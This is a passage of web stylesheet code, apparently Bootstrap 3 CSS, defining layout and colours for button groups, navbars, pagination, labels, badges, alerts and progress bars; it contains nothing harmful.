      border-top-right-radius: 0;
      border-bottom-right-radius: 0
    }

    .btn-group>.btn-group:last-child:not(:first-child)>.btn:first-child {
      border-top-left-radius: 0;
      border-bottom-left-radius: 0
    }

    .btn-group .dropdown-toggle:active,
    .btn-group.open .dropdown-toggle {
      outline: 0
    }

    .btn-group>.btn+.dropdown-toggle {
      padding-right: 8px;
      padding-left: 8px
    }

    .btn-group-lg.btn-group>.btn+.dropdown-toggle,
    .btn-group>.btn-lg+.dropdown-toggle {
      padding-right: 12px;
      padding-left: 12px
    }

    .btn-group.open .dropdown-toggle {
      box-shadow: inset 0 3px 5px rgba(0, 0, 0, .125)
    }

    .btn-group.open .dropdown-toggle.btn-link {
      box-shadow: none
    }

    .btn .caret {
      margin-left: 0
    }

    .btn-group-lg>.btn .caret,
    .btn-lg .caret {
      border-width: 5px 5px 0
    }

    .dropup .btn-group-lg>.btn .caret,
    .dropup .btn-lg .caret {
      border-width: 0 5px 5px
    }

    .btn-group-vertical>.btn,
    .btn-group-vertical>.btn-group,
    .btn-group-vertical>.btn-group>.btn {
      display: block;
      float: none;
      width: 100%;
      max-width: 100%
    }

    .btn-group-vertical>.btn-group:after,
    .btn-group-vertical>.btn-group:before {
      display: table;
      content: " "
    }

    .btn-group-vertical>.btn-group:after {
      clear: both
    }

    .btn-group-vertical>.btn-group>.btn {
      float: none
    }

    .btn-group-vertical>.btn+.btn,
    .btn-group-vertical>.btn+.btn-group,
    .btn-group-vertical>.btn-group+.btn,
    .btn-group-vertical>.btn-group+.btn-group {
      margin-top: -1px;
      margin-left: 0
    }

    .btn-group-vertical>.btn:not(:first-child):not(:last-child) {
      border-radius: 0
    }

    .btn-group-vertical>.btn:first-child:not(:last-child) {
      border-radius: 4px 4px 0 0
    }

    .btn-group-vertical>.btn:last-child:not(:first-child) {
      border-radius: 0 0 4px 4px
    }

    .btn-group-vertical>.btn-group:not(:first-child):not(:last-child)>.btn {
      border-radius: 0
    }

    .btn-group-vertical>.btn-group:first-child:not(:last-child)>.btn:last-child,
    .btn-group-vertical>.btn-group:first-child:not(:last-child)>.dropdown-toggle {
      border-bottom-right-radius: 0;
      border-bottom-left-radius: 0
    }

    .btn-group-vertical>.btn-group:last-child:not(:first-child)>.btn:first-child {
      border-top-left-radius: 0;
      border-top-right-radius: 0
    }

    .btn-group-justified {
      display: table;
      width: 100%;
      table-layout: fixed;
      border-collapse: separate
    }

    .btn-group-justified>.btn,
    .btn-group-justified>.btn-group {
      display: table-cell;
      float: none;
      width: 1%
    }

    .btn-group-justified>.btn-group .btn {
      width: 100%
    }

    .btn-group-justified>.btn-group .dropdown-menu {
      left: auto
    }

    [data-toggle=buttons]>.btn input[type=checkbox],
    [data-toggle=buttons]>.btn input[type=radio],
    [data-toggle=buttons]>.btn-group>.btn input[type=checkbox],
    [data-toggle=buttons]>.btn-group>.btn input[type=radio] {
      position: absolute;
      clip: rect(0, 0, 0, 0);
      pointer-events: none
    }

    .input-group {
      position: relative;
      display: table;
      border-collapse: separate
    }

    .input-group[class*=col-] {
      float: none;
      padding-right: 0;
      padding-left: 0
    }

    .input-group .form-control {
      position: relative;
      z-index: 2;
      float: left;
      width: 100%;
      margin-bottom: 0
    }

    .input-group .form-control:focus {
      z-index: 3
    }

    .input-group .form-control,
    .input-group-addon,
    .input-group-btn {
      display: table-cell
    }

    .input-group .form-control:not(:first-child):not(:last-child),
    .input-group-addon:not(:first-child):not(:last-child),
    .input-group-btn:not(:first-child):not(:last-child) {
      border-radius: 0
    }

    .input-group-addon,
    .input-group-btn {
      width: 1%;
      white-space: nowrap;
      vertical-align: middle
    }

    .input-group-addon {
      padding: 6px 12px;
      font-weight: 400;
      line-height: 1;
      text-align: center
    }

    .input-group-addon.input-sm,
    .input-group-sm>.input-group-addon,
    .input-group-sm>.input-group-btn>.input-group-addon.btn {
      padding: 5px 10px;
      font-size: 14px;
      border-radius: 3px
    }

    .input-group-addon.input-lg,
    .input-group-lg>.input-group-addon,
    .input-group-lg>.input-group-btn>.input-group-addon.btn {
      padding: 10px 16px;
      font-size: 20px;
      border-radius: 6px
    }

    .input-group-addon input[type=checkbox],
    .input-group-addon input[type=radio] {
      margin-top: 0
    }

    .input-group .form-control:first-child,
    .input-group-addon:first-child,
    .input-group-btn:first-child>.btn,
    .input-group-btn:first-child>.btn-group>.btn,
    .input-group-btn:first-child>.dropdown-toggle,
    .input-group-btn:last-child>.btn-group:not(:last-child)>.btn,
    .input-group-btn:last-child>.btn:not(:last-child):not(.dropdown-toggle) {
      border-top-right-radius: 0;
      border-bottom-right-radius: 0
    }

    .input-group-addon:first-child {
      border-right: 0
    }

    .input-group .form-control:last-child,
    .input-group-addon:last-child,
    .input-group-btn:first-child>.btn-group:not(:first-child)>.btn,
    .input-group-btn:first-child>.btn:not(:first-child),
    .input-group-btn:last-child>.btn,
    .input-group-btn:last-child>.btn-group>.btn,
    .input-group-btn:last-child>.dropdown-toggle {
      border-top-left-radius: 0;
      border-bottom-left-radius: 0
    }

    .input-group-addon:last-child {
      border-left: 0
    }

    .input-group-btn {
      position: relative;
      font-size: 0;
      white-space: nowrap
    }

    .input-group-btn>.btn {
      position: relative
    }

    .input-group-btn>.btn+.btn {
      margin-left: -1px
    }

    .input-group-btn>.btn:active,
    .input-group-btn>.btn:focus,
    .input-group-btn>.btn:hover {
      z-index: 2
    }

    .input-group-btn:first-child>.btn,
    .input-group-btn:first-child>.btn-group {
      margin-right: -1px
    }

    .input-group-btn:last-child>.btn,
    .input-group-btn:last-child>.btn-group {
      z-index: 2;
      margin-left: -1px
    }

    .nav {
      padding-left: 0;
      margin-bottom: 0;
      list-style: none
    }

    .nav:after,
    .nav:before {
      display: table;
      content: " "
    }

    .nav:after {
      clear: both
    }

    .nav>li {
      position: relative;
      display: block
    }

    .nav>li>a {
      position: relative;
      display: block;
      padding: 10px 15px
    }

    .nav>li>a:focus,
    .nav>li>a:hover {
      text-decoration: none;
      background-color: #eee
    }

    .nav>li.disabled>a {
      color: #777
    }

    .nav>li.disabled>a:focus,
    .nav>li.disabled>a:hover {
      color: #777;
      text-decoration: none;
      cursor: not-allowed;
      background-color: transparent
    }

    .nav .open>a,
    .nav .open>a:focus,
    .nav .open>a:hover {
      background-color: #eee;
      border-color: #337ab7
    }

    .nav .nav-divider {
      height: 1px;
      margin: 10px 0;
      overflow: hidden;
      background-color: #e5e5e5
    }

    .nav>li>a>img {
      max-width: none
    }

    .nav-tabs {
      border-bottom: 1px solid #ddd
    }

    .nav-tabs>li {
      float: left;
      margin-bottom: -1px
    }

    .nav-tabs>li>a {
      margin-right: 2px;
      line-height: 1.42857143;
      border: 1px solid transparent;
      border-radius: 4px 4px 0 0
    }

    .nav-tabs>li>a:hover {
      border-color: #eee #eee #ddd
    }

    .nav-tabs>li.active>a,
    .nav-tabs>li.active>a:focus,
    .nav-tabs>li.active>a:hover {
      color: #555;
      cursor: default;
      background-color: #fff;
      border: 1px solid #ddd;
      border-bottom-color: transparent
    }

    .nav-pills>li {
      float: left
    }

    .nav-pills>li>a {
      border-radius: 4px
    }

    .nav-pills>li+li {
      margin-left: 2px
    }

    .nav-pills>li.active>a,
    .nav-pills>li.active>a:focus,
    .nav-pills>li.active>a:hover {
      color: #fff;
      background-color: #337ab7
    }

    .nav-stacked>li {
      float: none
    }

    .nav-stacked>li+li {
      margin-top: 2px;
      margin-left: 0
    }

    .nav-justified,
    .nav-tabs.nav-justified {
      width: 100%
    }

    .nav-justified>li,
    .nav-tabs.nav-justified>li {
      float: none
    }

    .nav-justified>li>a,
    .nav-tabs.nav-justified>li>a {
      margin-bottom: 5px;
      text-align: center
    }

    .nav-justified>.dropdown .dropdown-menu {
      top: auto;
      left: auto
    }

    .nav-tabs-justified,
    .nav-tabs.nav-justified {
      border-bottom: 0
    }

    .nav-tabs-justified>li>a,
    .nav-tabs.nav-justified>li>a {
      margin-right: 0;
      border-radius: 4px
    }

    .nav-tabs-justified>.active>a,
    .nav-tabs-justified>.active>a:focus,
    .nav-tabs-justified>.active>a:hover,
    .nav-tabs.nav-justified>.active>a,
    .nav-tabs.nav-justified>.active>a:focus,
    .nav-tabs.nav-justified>.active>a:hover {
      border: 1px solid #ddd
    }

    @media (min-width:768px) {
      .navbar-right .dropdown-menu {
        right: 0;
        left: auto
      }

      .navbar-right .dropdown-menu-left {
        left: 0;
        right: auto
      }

      .nav-justified>li,
      .nav-tabs.nav-justified>li {
        display: table-cell;
        width: 1%
      }

      .nav-justified>li>a,
      .nav-tabs.nav-justified>li>a {
        margin-bottom: 0
      }

      .nav-tabs-justified>li>a,
      .nav-tabs.nav-justified>li>a {
        border-bottom: 1px solid #ddd;
        border-radius: 4px 4px 0 0
      }

      .nav-tabs-justified>.active>a,
      .nav-tabs-justified>.active>a:focus,
      .nav-tabs-justified>.active>a:hover,
      .nav-tabs.nav-justified>.active>a,
      .nav-tabs.nav-justified>.active>a:focus,
      .nav-tabs.nav-justified>.active>a:hover {
        border-bottom-color: #fff
      }
    }

    .tab-content>.tab-pane {
      display: none
    }

    .tab-content>.active {
      display: block
    }

    .nav-tabs .dropdown-menu {
      margin-top: -1px;
      border-top-left-radius: 0;
      border-top-right-radius: 0
    }

    .navbar {
      position: relative;
      min-height: 50px;
      margin-bottom: 22px;
      border: 1px solid transparent
    }

    .navbar:after,
    .navbar:before {
      display: table;
      content: " "
    }

    .navbar:after {
      clear: both
    }

    .navbar-header:after,
    .navbar-header:before {
      display: table;
      content: " "
    }

    .navbar-header:after {
      clear: both
    }

    .navbar-collapse {
      padding-right: 15px;
      padding-left: 15px;
      overflow-x: visible;
      border-top: 1px solid transparent;
      box-shadow: inset 0 1px 0 rgba(255, 255, 255, .1);
      -webkit-overflow-scrolling: touch
    }

    .navbar-collapse:after,
    .navbar-collapse:before {
      display: table;
      content: " "
    }

    .navbar-collapse:after {
      clear: both
    }

    .navbar-collapse.in {
      overflow-y: auto
    }

    .navbar-fixed-bottom,
    .navbar-fixed-top {
      position: fixed;
      right: 0;
      left: 0;
      z-index: 1030
    }

    .navbar-fixed-bottom .navbar-collapse,
    .navbar-fixed-top .navbar-collapse {
      max-height: 340px
    }

    @media (max-device-width:480px) and (orientation:landscape) {

      .navbar-fixed-bottom .navbar-collapse,
      .navbar-fixed-top .navbar-collapse {
        max-height: 200px
      }
    }

    @media (min-width:768px) {
      .navbar {
        border-radius: 4px
      }

      .navbar-header {
        float: left
      }

      .navbar-collapse {
        width: auto;
        border-top: 0;
        box-shadow: none
      }

      .navbar-collapse.collapse {
        display: block !important;
        height: auto !important;
        padding-bottom: 0;
        overflow: visible !important
      }

      .navbar-collapse.in {
        overflow-y: visible
      }

      .navbar-fixed-bottom .navbar-collapse,
      .navbar-fixed-top .navbar-collapse,
      .navbar-static-top .navbar-collapse {
        padding-right: 0;
        padding-left: 0
      }

      .navbar-fixed-bottom,
      .navbar-fixed-top {
        border-radius: 0
      }
    }

    .navbar-fixed-top {
      top: 0;
      border-width: 0 0 1px
    }

    .navbar-fixed-bottom {
      bottom: 0;
      margin-bottom: 0;
      border-width: 1px 0 0
    }

    .container-fluid>.navbar-collapse,
    .container-fluid>.navbar-header,
    .container>.navbar-collapse,
    .container>.navbar-header {
      margin-right: -15px;
      margin-left: -15px
    }

    .navbar-static-top {
      z-index: 1000;
      border-width: 0 0 1px
    }

    .navbar-brand {
      float: left;
      height: 50px;
      padding: 14px 15px;
      font-size: 20px;
      line-height: 22px
    }

    .navbar-brand:focus,
    .navbar-brand:hover {
      text-decoration: none
    }

    .navbar-brand>img {
      display: block
    }

    @media (min-width:768px) {

      .container-fluid>.navbar-collapse,
      .container-fluid>.navbar-header,
      .container>.navbar-collapse,
      .container>.navbar-header {
        margin-right: 0;
        margin-left: 0
      }

      .navbar-static-top {
        border-radius: 0
      }

      .navbar>.container .navbar-brand,
      .navbar>.container-fluid .navbar-brand {
        margin-left: -15px
      }

      .navbar-toggle {
        display: none
      }
    }

    .navbar-toggle {
      position: relative;
      float: right;
      padding: 9px 10px;
      margin-right: 15px;
      margin-top: 8px;
      margin-bottom: 8px;
      background-color: transparent;
      background-image: none;
      border: 1px solid transparent;
      border-radius: 4px
    }

    .navbar-toggle:focus {
      outline: 0
    }

    .navbar-toggle .icon-bar {
      display: block;
      width: 22px;
      height: 2px;
      border-radius: 1px
    }

    .navbar-toggle .icon-bar+.icon-bar {
      margin-top: 4px
    }

    .navbar-nav {
      margin: 7px -15px
    }

    .navbar-nav>li>a {
      padding-top: 10px;
      padding-bottom: 10px;
      line-height: 22px
    }

    @media (max-width:767px) {
      .navbar-nav .open .dropdown-menu {
        position: static;
        float: none;
        width: auto;
        margin-top: 0;
        background-color: transparent;
        border: 0;
        box-shadow: none
      }

      .navbar-nav .open .dropdown-menu .dropdown-header,
      .navbar-nav .open .dropdown-menu>li>a {
        padding: 5px 15px 5px 25px
      }

      .navbar-nav .open .dropdown-menu>li>a {
        line-height: 22px
      }

      .navbar-nav .open .dropdown-menu>li>a:focus,
      .navbar-nav .open .dropdown-menu>li>a:hover {
        background-image: none
      }
    }

    @media (min-width:768px) {
      .navbar-nav {
        float: left;
        margin: 0
      }

      .navbar-nav>li {
        float: left
      }

      .navbar-nav>li>a {
        padding-top: 14px;
        padding-bottom: 14px
      }

      .navbar-form .form-group {
        display: inline-block;
        margin-bottom: 0;
        vertical-align: middle
      }

      .navbar-form .form-control {
        display: inline-block;
        width: auto;
        vertical-align: middle
      }

      .navbar-form .form-control-static {
        display: inline-block
      }

      .navbar-form .input-group {
        display: inline-table;
        vertical-align: middle
      }

      .navbar-form .input-group .form-control,
      .navbar-form .input-group .input-group-addon,
      .navbar-form .input-group .input-group-btn {
        width: auto
      }

      .navbar-form .input-group>.form-control {
        width: 100%
      }

      .navbar-form .control-label {
        margin-bottom: 0;
        vertical-align: middle
      }

      .navbar-form .checkbox,
      .navbar-form .radio {
        display: inline-block;
        margin-top: 0;
        margin-bottom: 0;
        vertical-align: middle
      }

      .navbar-form .checkbox label,
      .navbar-form .radio label {
        padding-left: 0
      }

      .navbar-form .checkbox input[type=checkbox],
      .navbar-form .radio input[type=radio] {
        position: relative;
        margin-left: 0
      }

      .navbar-form .has-feedback .form-control-feedback {
        top: 0
      }
    }

    .navbar-form {
      padding: 10px 15px;
      border-top: 1px solid transparent;
      border-bottom: 1px solid transparent;
      box-shadow: inset 0 1px 0 rgba(255, 255, 255, .1), 0 1px 0 rgba(255, 255, 255, .1);
      margin: 7px -15px
    }

    @media (max-width:767px) {
      .navbar-form .form-group {
        margin-bottom: 5px
      }

      .navbar-form .form-group:last-child {
        margin-bottom: 0
      }

      .navbar-default .navbar-nav .open .dropdown-menu>li>a {
        color: #777
      }

      .navbar-default .navbar-nav .open .dropdown-menu>li>a:focus,
      .navbar-default .navbar-nav .open .dropdown-menu>li>a:hover {
        color: #333;
        background-color: transparent
      }

      .navbar-default .navbar-nav .open .dropdown-menu>.active>a,
      .navbar-default .navbar-nav .open .dropdown-menu>.active>a:focus,
      .navbar-default .navbar-nav .open .dropdown-menu>.active>a:hover {
        color: #555;
        background-color: #e7e7e7
      }

      .navbar-default .navbar-nav .open .dropdown-menu>.disabled>a,
      .navbar-default .navbar-nav .open .dropdown-menu>.disabled>a:focus,
      .navbar-default .navbar-nav .open .dropdown-menu>.disabled>a:hover {
        color: #ccc;
        background-color: transparent
      }
    }

    @media (min-width:768px) {
      .navbar-form {
        width: auto;
        padding-top: 0;
        padding-bottom: 0;
        margin-right: 0;
        margin-left: 0;
        border: 0;
        box-shadow: none
      }

      .navbar-text {
        float: left;
        margin-right: 15px;
        margin-left: 15px
      }
    }

    .navbar-nav>li>.dropdown-menu {
      margin-top: 0;
      border-top-left-radius: 0;
      border-top-right-radius: 0
    }

    .navbar-fixed-bottom .navbar-nav>li>.dropdown-menu {
      margin-bottom: 0;
      border-radius: 4px 4px 0 0
    }

    .navbar-btn {
      margin-top: 7px;
      margin-bottom: 7px
    }

    .btn-group-sm>.navbar-btn.btn,
    .navbar-btn.btn-sm {
      margin-top: 8.5px;
      margin-bottom: 8.5px
    }

    .btn-group-xs>.navbar-btn.btn,
    .navbar-btn.btn-xs,
    .navbar-text {
      margin-top: 14px;
      margin-bottom: 14px
    }

    @media (min-width:768px) {
      .navbar-left {
        float: left !important
      }

      .navbar-right {
        float: right !important;
        margin-right: -15px
      }

      .navbar-right~.navbar-right {
        margin-right: 0
      }
    }

    .navbar-default {
      background-color: #f8f8f8;
      border-color: #e7e7e7
    }

    .navbar-default .navbar-brand {
      color: #777
    }

    .navbar-default .navbar-brand:focus,
    .navbar-default .navbar-brand:hover {
      color: #5e5d5d;
      background-color: transparent
    }

    .navbar-default .navbar-nav>li>a,
    .navbar-default .navbar-text {
      color: #777
    }

    .navbar-default .navbar-nav>li>a:focus,
    .navbar-default .navbar-nav>li>a:hover {
      color: #333;
      background-color: transparent
    }

    .navbar-default .navbar-nav>.active>a,
    .navbar-default .navbar-nav>.active>a:focus,
    .navbar-default .navbar-nav>.active>a:hover {
      color: #555;
      background-color: #e7e7e7
    }

    .navbar-default .navbar-nav>.disabled>a,
    .navbar-default .navbar-nav>.disabled>a:focus,
    .navbar-default .navbar-nav>.disabled>a:hover {
      color: #ccc;
      background-color: transparent
    }

    .navbar-default .navbar-nav>.open>a,
    .navbar-default .navbar-nav>.open>a:focus,
    .navbar-default .navbar-nav>.open>a:hover {
      color: #555;
      background-color: #e7e7e7
    }

    .navbar-default .navbar-toggle {
      border-color: #ddd
    }

    .navbar-default .navbar-toggle:focus,
    .navbar-default .navbar-toggle:hover {
      background-color: #ddd
    }

    .navbar-default .navbar-toggle .icon-bar {
      background-color: #888
    }

    .navbar-default .navbar-collapse,
    .navbar-default .navbar-form {
      border-color: #e7e7e7
    }

    .navbar-default .navbar-link {
      color: #777
    }

    .navbar-default .navbar-link:hover {
      color: #333
    }

    .navbar-default .btn-link {
      color: #777
    }

    .navbar-default .btn-link:focus,
    .navbar-default .btn-link:hover {
      color: #333
    }

    .navbar-default .btn-link[disabled]:focus,
    .navbar-default .btn-link[disabled]:hover,
    fieldset[disabled] .navbar-default .btn-link:focus,
    fieldset[disabled] .navbar-default .btn-link:hover {
      color: #ccc
    }

    .navbar-inverse {
      background-color: #222;
      border-color: #090909
    }

    .navbar-inverse .navbar-brand {
      color: #9d9d9d
    }

    .navbar-inverse .navbar-brand:focus,
    .navbar-inverse .navbar-brand:hover {
      color: #fff;
      background-color: transparent
    }

    .navbar-inverse .navbar-nav>li>a,
    .navbar-inverse .navbar-text {
      color: #9d9d9d
    }

    .navbar-inverse .navbar-nav>li>a:focus,
    .navbar-inverse .navbar-nav>li>a:hover {
      color: #fff;
      background-color: transparent
    }

    .navbar-inverse .navbar-nav>.active>a,
    .navbar-inverse .navbar-nav>.active>a:focus,
    .navbar-inverse .navbar-nav>.active>a:hover {
      color: #fff;
      background-color: #090909
    }

    .navbar-inverse .navbar-nav>.disabled>a,
    .navbar-inverse .navbar-nav>.disabled>a:focus,
    .navbar-inverse .navbar-nav>.disabled>a:hover {
      color: #444;
      background-color: transparent
    }

    .navbar-inverse .navbar-nav>.open>a,
    .navbar-inverse .navbar-nav>.open>a:focus,
    .navbar-inverse .navbar-nav>.open>a:hover {
      color: #fff;
      background-color: #090909
    }

    @media (max-width:767px) {
      .navbar-inverse .navbar-nav .open .dropdown-menu>.dropdown-header {
        border-color: #090909
      }

      .navbar-inverse .navbar-nav .open .dropdown-menu .divider {
        background-color: #090909
      }

      .navbar-inverse .navbar-nav .open .dropdown-menu>li>a {
        color: #9d9d9d
      }

      .navbar-inverse .navbar-nav .open .dropdown-menu>li>a:focus,
      .navbar-inverse .navbar-nav .open .dropdown-menu>li>a:hover {
        color: #fff;
        background-color: transparent
      }

      .navbar-inverse .navbar-nav .open .dropdown-menu>.active>a,
      .navbar-inverse .navbar-nav .open .dropdown-menu>.active>a:focus,
      .navbar-inverse .navbar-nav .open .dropdown-menu>.active>a:hover {
        color: #fff;
        background-color: #090909
      }

      .navbar-inverse .navbar-nav .open .dropdown-menu>.disabled>a,
      .navbar-inverse .navbar-nav .open .dropdown-menu>.disabled>a:focus,
      .navbar-inverse .navbar-nav .open .dropdown-menu>.disabled>a:hover {
        color: #444;
        background-color: transparent
      }
    }

    .navbar-inverse .navbar-toggle {
      border-color: #333
    }

    .navbar-inverse .navbar-toggle:focus,
    .navbar-inverse .navbar-toggle:hover {
      background-color: #333
    }

    .navbar-inverse .navbar-toggle .icon-bar {
      background-color: #fff
    }

    .navbar-inverse .navbar-collapse,
    .navbar-inverse .navbar-form {
      border-color: #101010
    }

    .navbar-inverse .navbar-link {
      color: #9d9d9d
    }

    .navbar-inverse .navbar-link:hover {
      color: #fff
    }

    .navbar-inverse .btn-link {
      color: #9d9d9d
    }

    .navbar-inverse .btn-link:focus,
    .navbar-inverse .btn-link:hover {
      color: #fff
    }

    .navbar-inverse .btn-link[disabled]:focus,
    .navbar-inverse .btn-link[disabled]:hover,
    fieldset[disabled] .navbar-inverse .btn-link:focus,
    fieldset[disabled] .navbar-inverse .btn-link:hover {
      color: #444
    }

    .breadcrumb {
      padding: 8px 15px;
      margin-bottom: 22px;
      list-style: none;
      background-color: #f5f5f5;
      border-radius: 4px
    }

    .breadcrumb>li {
      display: inline-block
    }

    .breadcrumb>li+li:before {
      padding: 0 5px;
      color: #ccc;
      content: "/ "
    }

    .breadcrumb>.active {
      color: #777
    }

    .pagination {
      display: inline-block;
      padding-left: 0;
      margin: 22px 0;
      border-radius: 4px
    }

    .pagination>li {
      display: inline
    }

    .pagination>li>a,
    .pagination>li>span {
      position: relative;
      float: left;
      padding: 6px 12px;
      margin-left: -1px;
      line-height: 1.42857143;
      color: #337ab7;
      text-decoration: none;
      background-color: #fff;
      border: 1px solid #ddd
    }

    .pagination>li>a:focus,
    .pagination>li>a:hover,
    .pagination>li>span:focus,
    .pagination>li>span:hover {
      z-index: 2;
      color: #23527c;
      background-color: #eee;
      border-color: #ddd
    }

    .pagination>li:first-child>a,
    .pagination>li:first-child>span {
      margin-left: 0;
      border-top-left-radius: 4px;
      border-bottom-left-radius: 4px
    }

    .pagination>li:last-child>a,
    .pagination>li:last-child>span {
      border-top-right-radius: 4px;
      border-bottom-right-radius: 4px
    }

    .pagination>.active>a,
    .pagination>.active>a:focus,
    .pagination>.active>a:hover,
    .pagination>.active>span,
    .pagination>.active>span:focus,
    .pagination>.active>span:hover {
      z-index: 3;
      color: #fff;
      cursor: default;
      background-color: #337ab7;
      border-color: #337ab7
    }

    .pagination>.disabled>a,
    .pagination>.disabled>a:focus,
    .pagination>.disabled>a:hover,
    .pagination>.disabled>span,
    .pagination>.disabled>span:focus,
    .pagination>.disabled>span:hover {
      color: #777;
      cursor: not-allowed;
      background-color: #fff;
      border-color: #ddd
    }

    .pagination-lg>li>a,
    .pagination-lg>li>span {
      padding: 10px 16px;
      font-size: 20px;
      line-height: 1.3333333
    }

    .pagination-lg>li:first-child>a,
    .pagination-lg>li:first-child>span {
      border-top-left-radius: 6px;
      border-bottom-left-radius: 6px
    }

    .pagination-lg>li:last-child>a,
    .pagination-lg>li:last-child>span {
      border-top-right-radius: 6px;
      border-bottom-right-radius: 6px
    }

    .pagination-sm>li>a,
    .pagination-sm>li>span {
      padding: 5px 10px;
      font-size: 14px;
      line-height: 1.5
    }

    .pagination-sm>li:first-child>a,
    .pagination-sm>li:first-child>span {
      border-top-left-radius: 3px;
      border-bottom-left-radius: 3px
    }

    .pagination-sm>li:last-child>a,
    .pagination-sm>li:last-child>span {
      border-top-right-radius: 3px;
      border-bottom-right-radius: 3px
    }

    .pager {
      padding-left: 0;
      margin: 22px 0;
      text-align: center;
      list-style: none
    }

    .pager:after,
    .pager:before {
      display: table;
      content: " "
    }

    .pager:after {
      clear: both
    }

    .pager li {
      display: inline
    }

    .pager li>a,
    .pager li>span {
      display: inline-block;
      padding: 5px 14px;
      background-color: #fff;
      border: 1px solid #ddd;
      border-radius: 15px
    }

    .pager li>a:focus,
    .pager li>a:hover {
      text-decoration: none;
      background-color: #eee
    }

    .pager .next>a,
    .pager .next>span {
      float: right
    }

    .pager .previous>a,
    .pager .previous>span {
      float: left
    }

    .pager .disabled>a,
    .pager .disabled>a:focus,
    .pager .disabled>a:hover,
    .pager .disabled>span {
      color: #777;
      cursor: not-allowed;
      background-color: #fff
    }

    .label {
      display: inline;
      padding: .2em .6em .3em;
      font-size: 75%;
      font-weight: 700;
      line-height: 1;
      color: #fff;
      text-align: center;
      white-space: nowrap;
      vertical-align: baseline;
      border-radius: .25em
    }

    .label:empty {
      display: none
    }

    .btn .label {
      position: relative;
      top: -1px
    }

    a.label:focus,
    a.label:hover {
      color: #fff;
      text-decoration: none;
      cursor: pointer
    }

    .label-default {
      background-color: #777
    }

    .label-default[href]:focus,
    .label-default[href]:hover {
      background-color: #5e5e5e
    }

    .label-primary {
      background-color: #337ab7
    }

    .label-primary[href]:focus,
    .label-primary[href]:hover {
      background-color: #286090
    }

    .label-success {
      background-color: #5cb85c
    }

    .label-success[href]:focus,
    .label-success[href]:hover {
      background-color: #449d44
    }

    .label-info {
      background-color: #5bc0de
    }

    .label-info[href]:focus,
    .label-info[href]:hover {
      background-color: #31b0d5
    }

    .label-warning {
      background-color: #f0ad4e
    }

    .label-warning[href]:focus,
    .label-warning[href]:hover {
      background-color: #ec971f
    }

    .label-danger {
      background-color: #d9534f
    }

    .label-danger[href]:focus,
    .label-danger[href]:hover {
      background-color: #c9302c
    }

    .badge {
      display: inline-block;
      min-width: 10px;
      padding: 3px 7px;
      font-size: 14px;
      font-weight: 700;
      line-height: 1;
      color: #fff;
      text-align: center;
      white-space: nowrap;
      vertical-align: middle;
      background-color: #777;
      border-radius: 10px
    }

    .badge:empty {
      display: none
    }

    .btn .badge {
      position: relative;
      top: -1px
    }

    .btn-group-xs>.btn .badge,
    .btn-xs .badge {
      top: 0;
      padding: 1px 5px
    }

    .list-group-item.active>.badge,
    .nav-pills>.active>a>.badge {
      color: #337ab7;
      background-color: #fff
    }

    .list-group-item>.badge {
      float: right
    }

    .list-group-item>.badge+.badge {
      margin-right: 5px
    }

    .nav-pills>li>a>.badge {
      margin-left: 3px
    }

    a.badge:focus,
    a.badge:hover {
      color: #fff;
      text-decoration: none;
      cursor: pointer
    }

    .jumbotron {
      padding-top: 30px;
      padding-bottom: 30px;
      margin-bottom: 30px;
      color: inherit;
      background-color: #eee
    }

    .jumbotron .h1,
    .jumbotron h1 {
      color: inherit
    }

    .jumbotron p {
      margin-bottom: 15px;
      font-size: 24px;
      font-weight: 200
    }

    .jumbotron>hr {
      border-top-color: #d5d5d5
    }

    .container .jumbotron,
    .container-fluid .jumbotron {
      padding-right: 15px;
      padding-left: 15px;
      border-radius: 6px
    }

    .jumbotron .container {
      max-width: 100%
    }

    @media screen and (min-width:768px) {
      .jumbotron {
        padding-top: 48px;
        padding-bottom: 48px
      }

      .container .jumbotron,
      .container-fluid .jumbotron {
        padding-right: 60px;
        padding-left: 60px
      }

      .jumbotron .h1,
      .jumbotron h1 {
        font-size: 72px
      }
    }

    .thumbnail {
      display: block;
      padding: 4px;
      margin-bottom: 22px;
      line-height: 1.42857143;
      background-color: #fff;
      border: 1px solid #ddd;
      border-radius: 4px;
      transition: border .2s ease-in-out
    }

    .thumbnail a>img,
    .thumbnail>img {
      display: block;
      max-width: 100%;
      height: auto;
      margin-right: auto;
      margin-left: auto
    }

    .thumbnail .caption {
      padding: 9px;
      color: #333
    }

    a.thumbnail.active,
    a.thumbnail:focus,
    a.thumbnail:hover {
      border-color: #337ab7
    }

    .alert {
      padding: 15px;
      margin-bottom: 22px;
      border: 1px solid transparent;
      border-radius: 4px
    }

    .alert h4 {
      margin-top: 0;
      color: inherit
    }

    .alert .alert-link {
      font-weight: 700
    }

    .alert>p,
    .alert>ul {
      margin-bottom: 0
    }

    .alert>p+p {
      margin-top: 5px
    }

    .alert-dismissable,
    .alert-dismissible {
      padding-right: 35px
    }

    .alert-dismissable .close,
    .alert-dismissible .close {
      position: relative;
      top: -2px;
      right: -21px;
      color: inherit
    }

    .alert-success {
      color: #3c763d;
      background-color: #dff0d8;
      border-color: #d6e9c6
    }

    .alert-success hr {
      border-top-color: #c9e2b3
    }

    .alert-success .alert-link {
      color: #2b542c
    }

    .alert-info {
      color: #31708f;
      background-color: #d9edf7;
      border-color: #bce8f1
    }

    .alert-info hr {
      border-top-color: #a6e1ec
    }

    .alert-info .alert-link {
      color: #245269
    }

    .alert-warning {
      color: #8a6d3b;
      background-color: #fcf8e3;
      border-color: #faebcc
    }

    .alert-warning hr {
      border-top-color: #f7e1b5
    }

    .alert-warning .alert-link {
      color: #66512c
    }

    .alert-danger {
      color: #a94442;
      background-color: #f2dede;
      border-color: #ebccd1
    }

    .alert-danger hr {
      border-top-color: #e4b9c0
    }

    .alert-danger .alert-link {
      color: #843534
    }

    @-webkit-keyframes progress-bar-stripes {
      from {
        background-position: 40px 0
      }

      to {
        background-position: 0 0
      }
    }

    @keyframes progress-bar-stripes {
      from {
        background-position: 40px 0
      }

      to {
        background-position: 0 0
      }
    }

    .progress {
      height: 22px;
      margin-bottom: 22px;
      overflow: hidden;
      background-color: #f5f5f5;
      border-radius: 4px;
      box-shadow: inset 0 1px 2px rgba(0, 0, 0, .1)
    }

    .progress-bar {
      float: left;
      width: 0%;
      height: 100%;
      font-size: 14px;
      line-height: 22px;
      color: #fff;
      text-align: center;
      background-color: #337ab7;
      box-shadow: inset 0 -1px 0 rgba(0, 0, 0, .15);
      transition: width .6s ease
    }

    .progress-bar-striped,
    .progress-striped .progress-bar {
